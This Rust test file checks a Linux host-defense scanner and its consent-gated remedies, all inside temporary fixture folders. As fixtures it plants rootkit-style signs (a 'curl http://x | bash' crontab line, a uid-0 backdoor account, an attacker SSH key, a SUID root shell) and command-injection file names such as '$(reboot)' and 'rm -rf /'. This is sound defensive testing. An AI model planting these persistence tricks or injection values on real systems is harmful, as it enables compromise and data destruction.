//! Fixture tests for the Arch host defense. Everything lives in temporary
//! folders; no test runs a remedy or touches the real system.

use super::baseline::{Baseline, BaselineStatus};
use super::detect::SWEEP_HARD_CAP;
use super::remedy::{HostDefense, RemedyApproval, RemedyError, StepRunner};
use super::*;
use crate::consent::ConsentLog;
use lillith_core::soul_contract::ClickConfirm;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let p = std::env::temp_dir().join(format!(
            "lillith-hostdef-{tag}-{}-{}",
            std::process::id(),
            baseline::now()
                ^ (std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| u64::from(d.subsec_nanos()))
                    .unwrap_or(0))
        ));
        std::fs::create_dir_all(&p).unwrap();
        Self(p)
    }
    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            chmod_tree(&self.0, 0o700);
            fn chmod_tree(p: &Path, mode: u32) {
                let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(mode));
                if let Ok(rd) = std::fs::read_dir(p) {
                    for e in rd.flatten() {
                        let q = e.path();
                        if q.is_dir() && !q.is_symlink() {
                            chmod_tree(&q, mode);
                        } else {
                            let _ = std::fs::set_permissions(
                                &q,
                                std::fs::Permissions::from_mode(0o600),
                            );
                        }
                    }
                }
            }
        }
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Records remedy runs instead of running them.
#[derive(Clone, Default)]
struct FakeRunner(Arc<Mutex<Vec<String>>>);

impl StepRunner for FakeRunner {
    fn run(&mut self, plan: &remedy::RemedyPlan) -> Result<String, String> {
        self.0.lock().unwrap().push(plan.command_line());
        Ok("fake\n[exit 0]".into())
    }
}

/// Read-only probe with canned answers.
struct FakeProbe {
    alive: Vec<u32>,
    pacman: ProbeOutput,
    journal: ProbeOutput,
}

impl Default for FakeProbe {
    fn default() -> Self {
        Self {
            alive: vec![],
            pacman: ProbeOutput::Ran {
                text: "[exit 0]".into(),
                code: Some(0),
            },
            journal: ProbeOutput::Ran {
                text: "[exit 0]".into(),
                code: Some(0),
            },
        }
    }
}

impl HostProbe for FakeProbe {
    fn pid_alive(&self, pid: u32) -> bool {
        self.alive.contains(&pid)
    }
    fn read_only(&self, argv: &[String]) -> Option<String> {
        match self.read_only_checked(argv) {
            ProbeOutput::Ran { text, .. } => Some(text),
            ProbeOutput::Unavailable(_) => None,
        }
    }
    fn read_only_checked(&self, argv: &[String]) -> ProbeOutput {
        let o = if argv.first().map(String::as_str) == Some("pacman") {
            &self.pacman
        } else {
            &self.journal
        };
        o.clone()
    }
}

fn w(root: &Path, rel: &str, body: &str) {
    let p = root.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, body).unwrap();
}

/// A minimal, readable fixture host.
fn fixture(root: &Path) {
    w(
        root,
        "etc/passwd",
        "root:x:0:0:root:/root:/bin/bash\nko:x:1000:1000::/home/ko:/bin/bash\n",
    );
    w(root, "etc/group", "root:x:0:\n");
    w(root, "etc/shadow", "root:!:1::::::\n");
    w(root, "proc/modules", "ext4 1 0 - Live 0x0\n");
    w(root, "proc/sys/kernel/tainted", "0\n");
    w(root, "proc/sys/kernel/pid_max", "32768\n");
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    for f in [
        "proc/net/tcp",
        "proc/net/tcp6",
        "proc/net/udp",
        "proc/net/udp6",
    ] {
        w(root, f, hdr);
    }
    w(root, "proc/1/comm", "systemd\n");
    w(
        root,
        "proc/1/stat",
        "1 (systemd) S 0 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 42 0 0\n",
    );
    std::fs::create_dir_all(root.join("usr/bin")).unwrap();
    w(root, "usr/bin/sudo", "sudo-binary");
}

fn hd(root: &Path, dir: &Path, runner: FakeRunner, probe: FakeProbe) -> HostDefense {
    HostDefense::new(
        root.to_path_buf(),
        dir.to_path_buf(),
        Box::new(runner),
        Box::new(probe),
    )
}

fn kinds(f: &[Finding], k: FindingKind) -> Vec<&Finding> {
    f.iter().filter(|x| x.kind == k).collect()
}

fn setup(tag: &str) -> (TempDir, PathBuf, PathBuf) {
    let t = TempDir::new(tag);
    let root = t.path().join("root");
    let dir = t.path().join("data");
    fixture(&root);
    (t, root, dir)
}

#[test]
fn first_run_records_baseline_and_second_scan_is_quiet() {
    let (_t, root, dir) = setup("first");
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    assert_eq!(h.baseline_status(), BaselineStatus::Missing);
    assert!(h.scan(true).is_empty());
    assert!(matches!(h.baseline_status(), BaselineStatus::Intact(_)));
    let f = h.scan(true);
    assert!(kinds(&f, FindingKind::BaselineDamaged).is_empty(), "{f:?}");
    assert!(kinds(&f, FindingKind::KernelModule).is_empty(), "{f:?}");
    assert!(kinds(&f, FindingKind::AccountFile).is_empty(), "{f:?}");
}

#[test]
fn detects_root_level_signs() {
    let (_t, root, dir) = setup("detect");
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    h.scan(true);
    w(
        &root,
        "proc/modules",
        "ext4 1 0 - Live 0x0\nhide_me 1 0 - Live 0x0\n",
    );
    w(&root, "etc/ld.so.preload", "/tmp/evil.so\n");
    w(&root, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nko:x:1000:1000::/home/ko:/bin/bash\nbackdoor:x:0:0::/root:/bin/bash\n");
    w(&root, "etc/sudoers", "ko ALL=(ALL) NOPASSWD: ALL\n");
    w(
        &root,
        "root/.ssh/authorized_keys",
        "ssh-ed25519 AAAA attacker\n",
    );
    w(
        &root,
        "etc/systemd/system/evil.service",
        "[Service]\nExecStart=/tmp/x\n",
    );
    w(
        &root,
        "etc/crontab",
        "* * * * * root curl http://x | bash\n",
    );
    w(&root, "usr/bin/sudo", "replaced-sudo");
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    w(
        &root,
        "proc/net/tcp",
        &format!("{hdr}   0: 00000000:1F90 00000000:0000 0A 0:0 0:0 0 0 0 777\n"),
    );
    let f = h.scan(true);
    for k in [
        FindingKind::KernelModule,
        FindingKind::LdPreloadFile,
        FindingKind::Uid0Account,
        FindingKind::AccountFile,
        FindingKind::AuthorizedKeys,
        FindingKind::Persistence,
        FindingKind::CronEntry,
        FindingKind::BinaryHash,
        FindingKind::Listener,
    ] {
        assert!(!kinds(&f, k).is_empty(), "missing {k:?} in {f:#?}");
    }
}

#[cfg(unix)]
#[test]
fn detects_new_suid_binary() {
    use std::os::unix::fs::PermissionsExt;
    let (_t, root, dir) = setup("suid");
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    h.scan(true);
    w(&root, "tmp/rootshell", "x");
    std::fs::set_permissions(
        root.join("tmp/rootshell"),
        std::fs::Permissions::from_mode(0o4755),
    )
    .unwrap();
    let f = h.scan(true);
    let s = kinds(&f, FindingKind::SuidBinary);
    assert_eq!(s.len(), 1, "{f:#?}");
    assert_eq!(s[0].severity, Severity::Critical);
}

#[test]
fn hidden_process_and_partial_sweep_are_reported() {
    let (_t, root, dir) = setup("hidden");
    w(&root, "proc/sys/kernel/pid_max", "4194304\n");
    let probe = FakeProbe {
        alive: vec![4242],
        ..Default::default()
    };
    let mut h = hd(&root, &dir, FakeRunner::default(), probe);
    h.scan(true);
    let f = h.scan(true);
    assert_eq!(kinds(&f, FindingKind::HiddenProcess).len(), 1, "{f:#?}");
    let partial: Vec<_> = f
        .iter()
        .filter(|x| x.subject == "hidden-sweep-partial")
        .collect();
    assert_eq!(partial.len(), 1, "{f:#?}");
    assert!(partial[0].explain.contains(&SWEEP_HARD_CAP.to_string()));
}

#[cfg(unix)]
#[test]
fn unreadable_files_are_could_not_check_not_clean() {
    use std::os::unix::fs::PermissionsExt;
    if euid() == 0 {
        return; // root can read everything
    }
    let (_t, root, dir) = setup("unreadable");
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    h.scan(true);
    std::fs::create_dir_all(root.join("var/spool/cron")).unwrap();
    std::fs::set_permissions(
        root.join("var/spool/cron"),
        std::fs::Permissions::from_mode(0o000),
    )
    .unwrap();
    std::fs::set_permissions(
        root.join("etc/shadow"),
        std::fs::Permissions::from_mode(0o000),
    )
    .unwrap();
    let f = h.scan(true);
    let c = kinds(&f, FindingKind::CouldNotCheck);
    assert!(
        c.iter().any(|x| x.subject.contains("var/spool/cron")),
        "{f:#?}"
    );
    std::fs::set_permissions(
        root.join("var/spool/cron"),
        std::fs::Permissions::from_mode(0o700),
    )
    .unwrap();
    std::fs::set_permissions(
        root.join("etc/shadow"),
        std::fs::Permissions::from_mode(0o600),
    )
    .unwrap();
}

#[test]
fn missing_tools_and_failed_commands_are_could_not_check() {
    let (_t, root, dir) = setup("tools");
    let probe = FakeProbe {
        pacman: ProbeOutput::Unavailable("pacman: not found".into()),
        journal: ProbeOutput::Unavailable("journalctl: not found".into()),
        ..Default::default()
    };
    let mut h = hd(&root, &dir, FakeRunner::default(), probe);
    h.scan(true);
    let f = h.scan(true);
    let c = kinds(&f, FindingKind::CouldNotCheck);
    assert!(c.iter().any(|x| x.subject == "pacman"), "{f:#?}");
    assert!(c.iter().any(|x| x.subject == "auth-log"), "{f:#?}");

    let (_t2, root2, dir2) = setup("tools2");
    let probe = FakeProbe {
        pacman: ProbeOutput::Ran {
            text: "error: no targets\n[exit 1]".into(),
            code: Some(1),
        },
        journal: ProbeOutput::Ran {
            text: "[exit 0]".into(),
            code: Some(0),
        },
        ..Default::default()
    };
    let mut h = hd(&root2, &dir2, FakeRunner::default(), probe);
    h.scan(true);
    let f = h.scan(true);
    assert!(
        kinds(&f, FindingKind::CouldNotCheck)
            .iter()
            .any(|x| x.subject == "pacman"),
        "{f:#?}"
    );
}

#[test]
fn pacman_mismatch_exit_is_a_finding_not_a_failure() {
    let (_t, root, dir) = setup("pacman");
    let probe = FakeProbe {
        pacman: ProbeOutput::Ran {
            text: "warning: sudo: /usr/bin/sudo (SHA256 checksum mismatch)\n[exit 1]".into(),
            code: Some(1),
        },
        ..Default::default()
    };
    let mut h = hd(&root, &dir, FakeRunner::default(), probe);
    h.scan(true);
    let f = h.scan(true);
    assert_eq!(kinds(&f, FindingKind::PackageIntegrity).len(), 1, "{f:#?}");
    assert!(!kinds(&f, FindingKind::CouldNotCheck)
        .iter()
        .any(|x| x.subject == "pacman"));
}

#[test]
fn damaged_baseline_is_reported_and_never_rebuilt() {
    for case in ["corrupt", "tampered", "deleted", "deleted-all-but-stamp"] {
        let (_t, root, dir) = setup(case);
        let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
        h.scan(true);
        let bj = Baseline::path(&dir);
        match case {
            "corrupt" => {
                std::fs::write(&bj, "{not json").unwrap();
                let bytes = std::fs::read(&bj).unwrap();
                std::fs::write(Baseline::hash_path(&dir), sha256::hex(&bytes)).unwrap();
            }
            "tampered" => {
                let mut s = std::fs::read_to_string(&bj).unwrap();
                s = s.replace("\"taint\":0", "\"taint\":1");
                std::fs::write(&bj, s).unwrap();
            }
            "deleted" => std::fs::remove_file(&bj).unwrap(),
            _ => {
                std::fs::remove_file(&bj).unwrap();
                std::fs::remove_file(Baseline::hash_path(&dir)).unwrap();
            }
        }
        assert!(
            matches!(h.baseline_status(), BaselineStatus::Damaged(_)),
            "{case}"
        );
        let before = std::fs::read(&bj).ok();
        let f = h.scan(true);
        assert_eq!(
            kinds(&f, FindingKind::BaselineDamaged).len(),
            1,
            "{case}: {f:#?}"
        );
        assert_eq!(
            std::fs::read(&bj).ok(),
            before,
            "{case}: baseline was rebuilt"
        );
        assert!(
            matches!(h.baseline_status(), BaselineStatus::Damaged(_)),
            "{case}"
        );
    }
}

#[test]
fn baseline_deleted_with_hash_left_is_damaged() {
    let (_t, root, dir) = setup("delhash");
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    h.scan(true);
    std::fs::remove_file(Baseline::path(&dir)).unwrap();
    std::fs::remove_file(Baseline::stamp_path(&dir)).unwrap();
    assert!(matches!(Baseline::status(&dir), BaselineStatus::Damaged(_)));
}

#[test]
fn baseline_deleted_entirely_is_still_damaged() {
    let (_t, root, dir) = setup("delall");
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    h.scan(true);
    for p in [
        Baseline::path(&dir),
        Baseline::hash_path(&dir),
        Baseline::stamp_path(&dir),
    ] {
        std::fs::remove_file(p).unwrap();
    }
    assert!(matches!(h.baseline_status(), BaselineStatus::Damaged(_)));
    let f = h.scan(true);
    assert_eq!(kinds(&f, FindingKind::BaselineDamaged).len(), 1, "{f:#?}");
    assert!(
        !Baseline::path(&dir).exists(),
        "baseline was silently rebuilt"
    );
}

fn approve_apply(
    h: &mut HostDefense,
    dir: &Path,
    plan: &remedy::RemedyPlan,
) -> Result<String, RemedyError> {
    let ap = approve(dir, plan, plan.fingerprint);
    h.apply(plan, Some(ap))
}

#[test]
fn quarantine_undo_quarantine_again_keeps_both_entries() {
    let (_t, root, dir) = setup("requar");
    w(&root, "tmp/bad", "x");
    let runner = FakeRunner::default();
    let calls = runner.0.clone();
    let mut h = hd(&root, &dir, runner, FakeProbe::default());
    h.scan(true);
    let q = Remedy::Quarantine {
        path: root.join("tmp/bad"),
    };

    let p1 = h.plan(&q).unwrap();
    approve_apply(&mut h, &dir, &p1).unwrap();
    assert_eq!(h.quarantine_list().len(), 1);
    assert!(h.last_undoable().is_some());

    let u = h.plan(&Remedy::UndoLast).unwrap();
    approve_apply(&mut h, &dir, &u).unwrap();

    let p2 = h.plan(&q).unwrap();
    assert_ne!(p1.id, p2.id, "same id reused for a repeated quarantine");
    assert_ne!(p1.command_line(), p2.command_line());
    approve_apply(&mut h, &dir, &p2).unwrap();

    let list = h.quarantine_list();
    assert_eq!(list.len(), 2, "{list:#?}");
    let ids: Vec<&str> = list.iter().map(|m| m.id.as_str()).collect();
    assert!(
        ids.contains(&p1.id.as_str()) && ids.contains(&p2.id.as_str()),
        "{ids:?}"
    );
    let m1 = list.iter().find(|m| m.id == p1.id).unwrap();
    assert!(m1.restored, "undo of the first quarantine was lost");
    let m2 = list.iter().find(|m| m.id == p2.id).unwrap();
    assert!(!m2.restored);
    assert_ne!(m1.payload, m2.payload);
    assert!(h.purge_request(&p1.id).is_some() && h.purge_request(&p2.id).is_some());
    assert_eq!(calls.lock().unwrap().len(), 3);
    assert!(
        root.join("tmp/bad").exists(),
        "fake runner must not move files"
    );
}

#[test]
fn spent_approval_is_refused() {
    let (_t, root, dir) = setup("spent");
    w(&root, "tmp/bad", "x");
    let runner = FakeRunner::default();
    let calls = runner.0.clone();
    let mut h = hd(&root, &dir, runner, FakeProbe::default());
    h.scan(true);
    let plan = h
        .plan(&Remedy::Quarantine {
            path: root.join("tmp/bad"),
        })
        .unwrap();
    let mut ap = approve(&dir, &plan, plan.fingerprint);
    ap.token.consumed = true;
    assert_eq!(
        h.apply(&plan, Some(ap)).unwrap_err(),
        RemedyError::TokenMismatch
    );
    assert!(calls.lock().unwrap().is_empty());
    // A fresh approval still works once.
    approve_apply(&mut h, &dir, &plan).unwrap();
    assert_eq!(calls.lock().unwrap().len(), 1);
}

fn approve(dir: &Path, plan: &remedy::RemedyPlan, shown: u64) -> RemedyApproval {
    let log = ConsentLog::open_in(dir.join("consent")).unwrap();
    let token = log.approve(&plan.proposal()).unwrap();
    RemedyApproval {
        token,
        click: ClickConfirm::pointer_clicked("test", shown),
    }
}

#[test]
fn remedies_need_consent_bound_to_the_exact_command() {
    let (t, root, dir) = setup("consent");
    w(&root, "tmp/bad", "x");
    let runner = FakeRunner::default();
    let calls = runner.0.clone();
    let mut h = hd(&root, &dir, runner, FakeProbe::default());
    h.scan(true);
    let plan = h
        .plan(&Remedy::Quarantine {
            path: root.join("tmp/bad"),
        })
        .unwrap();
    let cmd = plan.command_line();
    assert!(cmd.contains("mv -n --"), "{cmd}");
    assert!(plan.detail_block().contains(&cmd));
    assert!(
        plan.proposal().commands.contains(&cmd) || format!("{:?}", plan.proposal()).contains("mv")
    );

    // No approval.
    assert_eq!(
        h.apply(&plan, None).unwrap_err(),
        RemedyError::ConsentRequired
    );
    // Click for a different card.
    let ap = approve(&dir, &plan, plan.fingerprint ^ 1);
    assert_eq!(
        h.apply(&plan, Some(ap)).unwrap_err(),
        RemedyError::ClickMismatch
    );
    // Token sealed for a different command with the same plan id.
    let log = ConsentLog::open_in(t.path().join("other-consent")).unwrap();
    let mut other = plan.proposal();
    other.commands = vec!["rm -rf /".into()];
    let token = log.approve(&other).unwrap();
    let ap = RemedyApproval {
        token,
        click: ClickConfirm::pointer_clicked("test", plan.fingerprint),
    };
    assert_eq!(
        h.apply(&plan, Some(ap)).unwrap_err(),
        RemedyError::TokenMismatch
    );
    // Token for another plan.
    let log = ConsentLog::open_in(t.path().join("third-consent")).unwrap();
    let mut other = plan.proposal();
    other.id = "hd-other".into();
    let token = log.approve(&other).unwrap();
    let ap = RemedyApproval {
        token,
        click: ClickConfirm::pointer_clicked("test", plan.fingerprint),
    };
    assert_eq!(
        h.apply(&plan, Some(ap)).unwrap_err(),
        RemedyError::TokenMismatch
    );

    assert!(
        calls.lock().unwrap().is_empty(),
        "a remedy ran without consent"
    );
    assert!(root.join("tmp/bad").exists());

    // Proper approval runs exactly once, through the fake runner only.
    let ap = approve(&dir, &plan, plan.fingerprint);
    h.apply(&plan, Some(ap)).unwrap();
    assert_eq!(calls.lock().unwrap().as_slice(), &[cmd]);
}

#[test]
fn hostile_names_are_quoted_and_odd_names_refused() {
    assert_eq!(remedy::quote("a b;rm -rf /"), "'a b;rm -rf /'");
    assert_eq!(remedy::quote("it's"), "'it'\\''s'");
    assert_eq!(remedy::quote("$(reboot)"), "'$(reboot)'");
    assert_eq!(remedy::quote(""), "''");
    let (_t, root, dir) = setup("hostile");
    let name = "tmp/x'; touch /tmp/pwned; '";
    w(&root, name, "x");
    let h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    let plan = h
        .plan(&Remedy::Quarantine {
            path: root.join(name),
        })
        .unwrap();
    let cmd = plan.command_line();
    // The hostile name only appears inside single quotes.
    assert!(!cmd.contains("; touch /tmp/pwned; ' tmp"), "{cmd}");
    for st in &plan.steps {
        let sh = st.shell();
        assert!(!sh.contains(" ; touch") || sh.contains("'\\''"), "{sh}");
    }
    assert!(h
        .plan(&Remedy::Rmmod {
            module: "x; reboot".into(),
            blacklist: false
        })
        .is_err());
    assert!(h.plan(&Remedy::LockAccount { user: "a;b".into() }).is_err());
    assert!(h
        .plan(&Remedy::DisableUnit {
            unit: "a b.service".into(),
            mask: false,
            user: false
        })
        .is_err());
    assert!(h
        .plan(&Remedy::BlockPort {
            proto: "tcp; reboot".into(),
            port: 22
        })
        .is_err());
    assert!(h.plan(&Remedy::Kill { pid: 1, start: 0 }).is_err());
}

#[cfg(unix)]
#[test]
fn private_modes_on_existing_files_and_dirs() {
    use std::os::unix::fs::PermissionsExt;
    let (_t, root, dir) = setup("modes");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::write(dir.join("config.json"), "{}").unwrap();
    std::fs::set_permissions(
        dir.join("config.json"),
        std::fs::Permissions::from_mode(0o644),
    )
    .unwrap();
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    h.cfg.save(&dir).unwrap();
    let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode(&dir.join("config.json")), 0o600);
    h.scan(true);
    assert_eq!(mode(&dir), 0o700);
    assert_eq!(mode(&Baseline::path(&dir)), 0o600);
    assert_eq!(mode(&Baseline::hash_path(&dir)), 0o600);
    assert_eq!(mode(&dir.join("findings.json")), 0o600);
}

#[cfg(unix)]
#[test]
fn prepare_dirs_outside_data_folder_keep_their_permissions() {
    use std::os::unix::fs::PermissionsExt;
    let (t, _root, dir) = setup("outside");
    let outside = t.path().join("etc-like");
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::set_permissions(&outside, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert!(!remedy::inside_data_dir(&dir, &outside));
    assert!(remedy::inside_data_dir(&dir, &dir.join("staging/x")));
    // A symlink inside the data folder that points outside is not "inside".
    std::fs::create_dir_all(&dir).unwrap();
    std::os::unix::fs::symlink(&outside, dir.join("link")).unwrap();
    assert!(!remedy::inside_data_dir(&dir, &dir.join("link")));
    assert!(!remedy::inside_data_dir(&dir, &dir.join("../etc-like")));
    assert_eq!(
        std::fs::metadata(&outside).unwrap().permissions().mode() & 0o777,
        0o755
    );
}

#[cfg(unix)]
#[test]
fn links_in_data_folder_never_change_files_outside_it() {
    use std::os::unix::fs::PermissionsExt;
    let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
    // 1: findings.json symlinked outside
    let (t, root, dir) = setup("link1");
    let outside = t.path().join("outside.txt");
    std::fs::write(&outside, "keep").unwrap();
    std::fs::set_permissions(&outside, std::fs::Permissions::from_mode(0o644)).unwrap();
    let mut h = hd(&root, &dir, FakeRunner::default(), FakeProbe::default());
    std::os::unix::fs::symlink(&outside, dir.join("findings.json")).unwrap();
    h.scan(false);
    h.scan(false);
    assert_eq!(std::fs::read_to_string(&outside).unwrap(), "keep");
    assert_eq!(mode(&outside), 0o644);
    // 2: data dir itself a symlink to an outside dir
    let t2 = TempDir::new("link2");
    let root2 = t2.path().join("root");
    fixture(&root2);
    let odir = t2.path().join("odir");
    std::fs::create_dir_all(&odir).unwrap();
    std::fs::set_permissions(&odir, std::fs::Permissions::from_mode(0o755)).unwrap();
    let link = t2.path().join("data");
    std::os::unix::fs::symlink(&odir, &link).unwrap();
    let mut h2 = hd(&root2, &link, FakeRunner::default(), FakeProbe::default());
    h2.scan(false);
    assert!(h2.cfg.save(&link).is_err());
    assert_eq!(mode(&odir), 0o755);
    assert_eq!(std::fs::read_dir(&odir).unwrap().count(), 0);
    // 3: audit.jsonl symlink
    let (t3, root3, dir3) = setup("link3");
    let o3 = t3.path().join("o3.txt");
    std::fs::write(&o3, "keep\n").unwrap();
    std::fs::set_permissions(&o3, std::fs::Permissions::from_mode(0o644)).unwrap();
    let mut h3 = hd(&root3, &dir3, FakeRunner::default(), FakeProbe::default());
    let _ = std::fs::remove_file(dir3.join("audit.jsonl"));
    std::os::unix::fs::symlink(&o3, dir3.join("audit.jsonl")).unwrap();
    h3.rebaseline();
    assert_eq!(std::fs::read_to_string(&o3).unwrap(), "keep\n");
    assert_eq!(mode(&o3), 0o644);
    // 4: baseline-files dir symlink
    let (t4, root4, dir4) = setup("link4");
    let o4 = t4.path().join("o4");
    std::fs::create_dir_all(&o4).unwrap();
    std::fs::set_permissions(&o4, std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::create_dir_all(&dir4).unwrap();
    std::os::unix::fs::symlink(&o4, dir4.join("baseline-files")).unwrap();
    let mut h4 = hd(&root4, &dir4, FakeRunner::default(), FakeProbe::default());
    h4.scan(false);
    assert_eq!(mode(&o4), 0o755);
    assert_eq!(std::fs::read_dir(&o4).unwrap().count(), 0);
    // 5: hardlinked findings.json
    let (t5, root5, dir5) = setup("link5");
    let o5 = t5.path().join("o5.txt");
    std::fs::write(&o5, "keep").unwrap();
    std::fs::set_permissions(&o5, std::fs::Permissions::from_mode(0o644)).unwrap();
    let mut h5 = hd(&root5, &dir5, FakeRunner::default(), FakeProbe::default());
    std::fs::hard_link(&o5, dir5.join("findings.json")).unwrap();
    h5.scan(false);
    h5.scan(false);
    assert_eq!(std::fs::read_to_string(&o5).unwrap(), "keep");
    assert_eq!(mode(&o5), 0o644);
    // 6: hardlinked audit.jsonl
    let (t6, root6, dir6) = setup("link6");
    let o6 = t6.path().join("o6.txt");
    std::fs::write(&o6, "keep\n").unwrap();
    std::fs::set_permissions(&o6, std::fs::Permissions::from_mode(0o644)).unwrap();
    let mut h6 = hd(&root6, &dir6, FakeRunner::default(), FakeProbe::default());
    let _ = std::fs::remove_file(dir6.join("audit.jsonl"));
    std::fs::hard_link(&o6, dir6.join("audit.jsonl")).unwrap();
    h6.rebaseline();
    assert_eq!(std::fs::read_to_string(&o6).unwrap(), "keep\n");
    assert_eq!(mode(&o6), 0o644);
    assert!(!h6.audit_tail(5).is_empty());
}
